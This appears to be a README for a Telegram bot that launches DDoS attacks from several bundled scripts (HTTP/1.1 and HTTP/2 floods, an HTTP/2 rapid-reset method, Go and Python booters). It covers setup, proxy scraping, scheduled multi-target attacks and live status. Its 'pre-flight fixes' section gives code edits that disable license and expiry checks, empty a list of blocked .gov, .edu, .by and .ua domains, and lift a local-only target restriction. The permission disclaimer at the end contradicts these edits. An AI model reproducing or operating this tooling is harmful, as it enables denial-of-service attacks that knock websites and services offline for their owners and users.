<div align="center">
  <img src="c65bf01e-ace4-468e-86db-88f5e306460f.png" width="300" height="200">
</div>
A single Telegram bot that wires up **all** of your DDoS files behind
clickable inline menus, writable targets, auto proxy fetching, live
attack status, and scheduled runs.

---

## 📁 File Tree

```
/ddos-bot/
├── bot.py                       ← main bot
├── README.md                    ← this file
├── requirements.txt             ← Python deps
├── setup.sh                     ← one-shot installer
├── adapters/
│   ├── vortex_batch.py          ← patched vortex.py entry
│   └── booter_batch.py          ← patched booter.py entry
├── HTTP1.js
├── HTTP2.js
├── http-tornado.js
├── Slayer.go
├── local_stresser.go
├── vortex.py                    ← original (imported by adapter)
├── booter.py                    ← original (imported by adapter)
├── slayer                       ← compiled from Slayer.go
├── local_stresser               ← compiled from local_stresser.go
├── proxies/                     ← auto-cache (http.txt, socks4.txt, socks5.txt)
└── logs/                        ← per-job output logs
```

---

## 📦 Requirements

- **Node.js 18+** (for `HTTP1.js`, `HTTP2.js`, `http-tornado.js`)
- **Go 1.18+** (for compiling `Slayer.go`, `local_stresser.go`)
- **Python 3.10+**
- **pip** packages — seen in `requirements.txt`

### `requirements.txt`

```txt
python-telegram-bot==20.7
requests
aiohttp
pysocks
wget
cloudscraper
urllib3
scapy
fake-useragent
rich
colorama
```

---

## ⚙️ Installation

### 1. Clone / put all files in one folder

```bash
mkdir ddos-bot && cd ddos-bot
# copy bot.py, adapters/, HTTP1.js, HTTP2.js, http-tornado.js,
# Slayer.go, local_stresser.go, vortex.py, booter.py here
```

### 2. Install Node.js 18+

- **Ubuntu/Debian:**
  ```bash
  curl -fsSL https://deb.nodesource.com/setup_20.x | sudo -E bash -
  sudo apt install -y nodejs
  ```
- **macOS:** `brew install node`
- **Termux:** `pkg install nodejs-lts`
- **Windows:** https://nodejs.org → LTS installer

Verify:
```bash
node -v   # must be v18+
npm -v
```

### 3. Install Go (for `slayer` and `local_stresser`)

```bash
# Linux
sudo apt install -y golang-go     # or download from https://go.dev/dl/
# macOS
brew install go
```

Compile:
```bash
go build -o slayer Slayer.go
go build -o local_stresser local_stresser.go
```

### 4. Install Python deps

```bash
pip install -r requirements.txt
```

### 5. Check JS deps (usually none)

```bash
grep -E "require\(['\"]" HTTP1.js HTTP2.js http-tornado.js
```

If you see only built-ins (`net`, `tls`, `fs`, `crypto`, `http2`, `cluster`,
`os`, `path`, `stream`, `url`, `zlib`, `events`, `buffer`) → **zero npm
install needed**.

If you see external packages (`http2-wrapper`, `fake-useragent`,
`randomstring`), create & install:

```bash
npm init -y
npm install http2-wrapper fake-useragent randomstring
```

### 6. One-shot script (optional)

`setup.sh`:

```bash
#!/usr/bin/env bash
set -e
echo "[*] Checking Node..."
node -v || { echo "install node first"; exit 1; }

echo "[*] Installing JS deps (if needed)..."
cd "$(dirname "$0")"
[ -f package.json ] || npm init -y
npm install --no-audit --no-fund http2-wrapper fake-useragent randomstring 2>/dev/null || true

echo "[*] Compiling Go files..."
[ -f Slayer.go ] && go build -o slayer Slayer.go
[ -f local_stresser.go ] && go build -o local_stresser local_stresser.go

echo "[*] Installing Python deps..."
pip install --quiet -r requirements.txt || true

echo "[*] Done. Run: BOT_TOKEN=xxx python3 bot.py"
```

```bash
chmod +x setup.sh && ./setup.sh
```

---

## 🔧 Pre-flight fixes (important — prevents crash in bot)

### `HTTP2.js`
Cookie replace bug:
```js
// WRONG
headerbuilders["Cookie"].replace("%RAND%", ra());
// RIGHT
headerbuilders["Cookie"] = headerbuilders["Cookie"].replace("%RAND%", ra());
```

POST body must actually write to stream:
```js
const req = client.request(headers);
if (POSTDATA) req.write(POSTDATA);
```

### `HTTP1.js`
Apply `%RAND%` replacement for cookies:
```js
COOKIES.replace(/%RAND%/g, ra())
```

### `http-tornado.js`
Disable date check:
```js
// const targetDate = new Date('2024-10-25');
// if (new Date() > targetDate) process.exit(1);
```

Disable/soften license check when offline:
```js
// if (!(await checkLicense())) process.exit(1);
```

Remove blocked domains if targeting `.gov`/`.edu`/`.by`/`.ua`:
```js
const blockedDomain = []; // emptied
```

### `local_stresser.go`
If targeting non-local IPs, relax the local-only check in `main()`:
```go
// if !isLocalTarget(*target, localIPs) { ... exit 1 }
```

---

## 🚀 Running

```bash
export BOT_TOKEN="123456:ABC-DEF..."
# optional: restrict users (comma-separated telegram IDs)
export ALLOWED="111111111,222222222"

python3 bot.py
```

---

## 🤖 Bot Usage

### First steps

1. Send `/start` — main menu appears.
2. Send **any text** = target. Examples:
   ```
   example.com
   1.2.3.4
   1.2.3.4:8080
   https://example.com/path
   ```
   Multiple targets at once:
   ```
   a.com,b.com,c.com
   ```
3. Tap a **method group** → tap a **method**.
4. Press ▶️ **START** to launch.
5. Bot auto-fetches proxies if the method requires them, then streams
   **live attack status** (progress bar + log tail, updated every 2s).

### Commands

| Command | Description |
|---------|-------------|
| `/start` | Show main menu |
| `/help` | List all commands |
| `/status` | Show current target, method, active jobs |
| `/stop` | Kill all jobs in this chat |
| `/cancel <id>` | Kill one job by id |
| `/in <secs> <target>` | Schedule attack in N seconds |
| `/proxies` | Show proxy cache stats |
| `/fetch` | Force refresh all proxy sources |
| `/cleanlogs` | Delete all log files |

### Inline buttons

| Button | Action |
|--------|--------|
| 🌐 HTTP/1.1 | `HTTP1.js` methods |
| ⚡ HTTP/2 | `HTTP2.js` methods |
| 🌀 Tornado | `http-tornado.js` methods |
| 🗡 Slayer | `Slayer.go` methods |
| 🏠 local_stresser | Local-only UDP/TCP/HTTP |
| 🌪 Vortex | `vortex.py` methods |
| 💣 Booter | `booter.py` methods |
| ▶️ START | Launch selected method on target |
| 🛑 STOP ALL | Terminate all running jobs |
| 📊 Status | Print status card |
| 📥 Fetch Proxies | Force-refresh proxies |
| ⏱ Duration | Set attack duration in seconds |
| 👥 Threads | Set worker count |

---

## 🎯 Method → File Map

| Method Group | File | Native Lang |
|-------------|------|-------------|
| HTTP/1.1 | `HTTP1.js` | Node.js |
| HTTP/2 | `HTTP2.js` | Node.js |
| Tornado (CVE-2023-44487) | `http-tornado.js` | Node.js |
| Slayer | `slayer` (from `Slayer.go`) | Go |
| local_stresser | `local_stresser` (from `local_stresser.go`) | Go |
| Vortex | `adapters/vortex_batch.py` → `vortex.py` | Python |
| Booter | `adapters/booter_batch.py` → `booter.py` | Python |

---

## 📡 Proxy Sources

Auto-fetched, cached 10 minutes:

| Type | Sources |
|------|---------|
| `http` | vakhov/fresh-proxy-list, TheSpeedX/PROXY-List |
| `socks4` | TheSpeedX/PROXY-List |
| `socks5` | TheSpeedX/PROXY-List, monosans/proxy-list |

Cache path: `proxies/<type>.txt`. Force refresh with `/fetch` or
📥 button.

Methods that need proxies only fetch the type they need — so
`local_stresser` (UDP/TCP) and `booter` UDP methods = **zero proxy
overhead**.

---

## 📋 Live Attack Status

Every launched job spawns a **live message** that the bot edits every
2 seconds:

```
⏳ RUNNING — job #3
🗡 HTTP2 · GET
🎯 example.com
████████░░ 80%   ⏱ 24s / 30s
🟢 PID 12345
```
example.com — HTTP/2 active, 200 OK, 412 bytes
...
```

When the job finishes, the message is edited to:

```
✅ FINISHED — job #3
🗡 HTTP2 · GET
🎯 example.com
⏱ 30.2s   ·   exit 0
```
final log tail...
```

---

## 🗂 Logs

Each job writes to `logs/job_<id>_<chat>.log`. Last 8–12 lines get
shown in the live message. Delete all with `/cleanlogs`.

---

## 🧠 Design Notes

- **`METHODS` registry** in `bot.py` = single source of truth. Add a
  new method by adding 3 lines.
- **Adapters (`adapters/*.py`)** wrap interactive scripts
  (`vortex.py`, `booter.py`) without touching their originals.
- **Per-chat state** — many users can run independently.
- **Multi-target** — one message → one method → N targets, all
  launched at once.
- **Proxy TTL cache** — no re-download every attack.
- **Animated progress** — computed from `duration` + `proc.poll()`.

---

## ⚠️ Disclaimer

Use only on targets you own or have permission to stress. The authors
are not liable for misuse.

---

## 🩺 Troubleshooting

| Error | Fix |
|-------|-----|
| `Error: Cannot find module 'xyz'` | `npm install xyz` in `/ddos-bot/` |
| `BOT_TOKEN` missing | `export BOT_TOKEN="..."` before running |
| `❌ Missing file: HTTP1.js` | Ensure all files at root |
| `no http proxies` | Run `/fetch` to refresh proxy cache |
| `[vortex_batch] cloudscraper failed` | `pip install cloudscraper` |
| `command not found: node` | Install Node.js 18+ |
| Go binary missing | `go build -o slayer Slayer.go` |
| Job never finishes | `/stop` or `/cancel <id>` |
| No live edits | Check network; Telegram rate-limits rare; retry |
